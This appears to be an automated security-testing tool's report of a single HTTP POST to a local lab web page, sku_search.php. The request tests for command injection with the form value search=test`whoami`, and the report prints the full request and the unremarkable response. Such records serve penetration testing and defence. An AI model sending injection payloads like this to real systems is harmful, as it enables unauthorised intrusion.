# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: cmdi_backtick_whoami_test
- **Call ID**: 3EP0eCtfpv05E8V45QBCs8Ifmkn

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: search=test`whoami`
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (276 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 23
Content-Type: application/x-www-form-urlencoded

search=test%60whoami%60
[info] remote 127.0.0.1:8081 is open
[info] dns: 243ns, connect: 154.259µs, server: 17.314004ms, total: 17.940528ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:276] saved to /home/djx/yakit-projects/temp/http-request-3650807248.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-3791899193.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 14:29:49 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
